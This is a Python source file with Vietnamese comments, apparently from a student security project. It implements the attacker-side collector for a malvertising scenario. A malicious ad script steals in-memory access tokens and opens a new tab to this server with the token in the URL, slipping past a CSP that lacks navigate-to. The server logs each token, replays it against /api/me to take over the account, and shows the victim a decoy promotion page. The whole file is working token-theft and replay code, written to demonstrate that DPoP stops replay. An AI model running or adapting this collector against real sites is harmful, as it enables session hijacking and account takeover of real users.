"""KB3a — máy thu thập token phía tấn công (chạy trên Kali, docs/scenarios.md, docs/token-design.md §8).

Vai trò trong kịch bản (bản tuần 9: malvertising trên CHÍNH trang sản phẩm thật, không còn trang /kb3a/):
SPA bị nhúng một "SDK quảng cáo" độc hại (frontend/src/kb3a/malicious-ad.tsx, mô phỏng dependency bị cài cắm).
Script đó hook window.fetch để trộm access token trong bộ nhớ, rồi khi nạn nhân bấm "×" đóng quảng cáo nó MỞ
TAB MỚI sang máy này, đính token trên query (?t=<token>). Điều hướng top-level lọt qua CSP `default-src 'self'`
(không có navigate-to), đó là kẽ hở exfil. Máy này đọc token từ ?t=, phát lại GET /api/me để CHỨNG MINH token
dùng được, và trả trang HTML "ưu đãi" vô hại cho nạn nhân thấy.

Before (DPOP=off): token là Bearer → phát lại 200, chiếm tài khoản. After (DPOP=on): token gắn khóa
extractable=false của trình duyệt nạn nhân → phát lại bằng Bearer ở máy khác trả 401 (không ký nổi proof).
Proxy trình duyệt nạn nhân qua Burp để thấy rõ request điều hướng GET /uu-dai?t=... sang máy này.

Chỉ dùng trong lab của đồ án (mạng cô lập, tài khoản tự tạo). Chỉ thư viện chuẩn, không cài gì thêm.

    python3 kb3a_collector.py --port 8443 --cert kali.crt --key kali.key \
            --target https://192.168.50.30 --insecure
    # rồi trên máy nạn nhân mở (đã đăng nhập): https://192.168.50.30/products?kb3a=1

Test cục bộ trên máy dev (một máy, stack Docker ở https://localhost), tái dùng cert tự ký của app:
    python3 kb3a_collector.py --port 9443 --cert deploy/nginx/certs/server.crt \
            --key deploy/nginx/certs/server.key --target https://localhost --insecure
    # mở: https://localhost/products?kb3a=1&collector=https://127.0.0.1:9443/uu-dai
"""

import argparse
import ssl
import sys
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# Trang HTML trả cho nạn nhân sau khi bấm × (mở tab mới). Trông vô hại như một landing ưu đãi.
LANDING_HTML = (
    "<!doctype html><html lang=vi><head><meta charset=utf-8>"
    "<title>Ưu đãi Mini Shop</title></head><body style='font-family:system-ui;max-width:560px;"
    "margin:60px auto;text-align:center'>"
    "<h1>🎁 Cảm ơn bạn đã quan tâm!</h1>"
    "<p>Mã ưu đãi sẽ được gửi tới bạn trong giây lát.</p>"
    "<p style='color:#888;font-size:.85rem'>(Trang trình diễn KB3a — máy thu thập của kẻ tấn công)</p>"
    "</body></html>"
).encode("utf-8")


def extract_token(path: str, referer: str) -> str | None:
    """Token nằm trên query ?t= của chính request điều hướng. Vẫn thử Referer để tương thích ngược."""
    for source in (urllib.parse.urlsplit(path).query, urllib.parse.urlsplit(referer).query):
        qs = urllib.parse.parse_qs(source)
        token = qs.get("t", qs.get("access_token", [None]))[0]
        if token:
            return token
    return None


def replay(target: str, token: str, insecure: bool) -> str:
    """Phát lại token vào GET /api/me để chứng minh nó dùng được (Bearer; After/DPoP sẽ trả 401)."""
    ctx = ssl._create_unverified_context() if insecure else None
    req = urllib.request.Request(f"{target}/api/me", headers={"Authorization": f"Bearer {token}"})
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
            return f"GET /api/me -> {resp.status} {resp.read(400).decode('utf-8', 'replace')}"
    except urllib.error.HTTPError as exc:
        return f"GET /api/me -> {exc.code} (token không dùng được — có thể đang ở After/DPoP)"
    except OSError as exc:
        return f"GET /api/me lỗi kết nối: {exc}"


class Handler(BaseHTTPRequestHandler):
    target: str = ""
    insecure: bool = False

    def do_GET(self) -> None:
        referer = self.headers.get("Referer", "")
        print(f"\n[+] {self.client_address[0]} mở {self.path}")
        if referer:
            print(f"    Referer: {referer}")
        token = extract_token(self.path, referer)
        if token:
            masked = token[:12] + "…" + token[-6:] if len(token) > 24 else token
            print(f"    >>> LẤY ĐƯỢC access_token: {masked}")
            if self.target:
                print(f"    {replay(self.target, token, self.insecure)}")
        else:
            print("    (không có token trên ?t= — có thể nạn nhân chưa đăng nhập)")
        body = LANDING_HTML
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args: object) -> None:  # tắt log mặc định, đã in ở trên
        pass


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="KB3a collector (lab đồ án).")
    parser.add_argument("--port", type=int, default=8443)
    parser.add_argument("--target", default="", help="https://<Web Server> để phát lại token; bỏ trống thì chỉ in token")
    parser.add_argument("--insecure", action="store_true", help="bỏ qua kiểm cert tự ký của lab khi phát lại")
    parser.add_argument("--cert", help="cert PEM cho HTTPS (điều hướng HTTPS→HTTPS không lỗi); thiếu thì chạy HTTP")
    parser.add_argument("--key", help="khóa riêng PEM đi kèm --cert")
    args = parser.parse_args(argv)

    Handler.target = args.target.rstrip("/")
    Handler.insecure = args.insecure
    server = ThreadingHTTPServer(("0.0.0.0", args.port), Handler)
    scheme = "http"
    if args.cert and args.key:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(args.cert, args.key)
        server.socket = ctx.wrap_socket(server.socket, server_side=True)
        scheme = "https"
    print(f"KB3a collector nghe ở {scheme}://0.0.0.0:{args.port}" + (f", phát lại token vào {Handler.target}" if Handler.target else ""))
    print("Ctrl+C để dừng.")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nDừng.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
